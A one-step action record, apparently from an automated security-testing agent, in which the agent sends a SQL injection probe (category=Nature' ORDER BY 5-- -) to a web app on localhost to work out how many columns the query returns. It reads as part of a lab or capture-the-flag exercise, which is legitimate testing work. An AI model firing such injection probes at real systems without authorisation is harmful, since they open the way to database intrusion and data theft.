# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用ORDER BY 5定位列数上界

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若正常则列数\u003e=5，若报错则列数\u003c5","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' ORDER BY 5-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"用ORDER BY 5定位列数上界","identifier":"sqli_order_by_col_detect","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

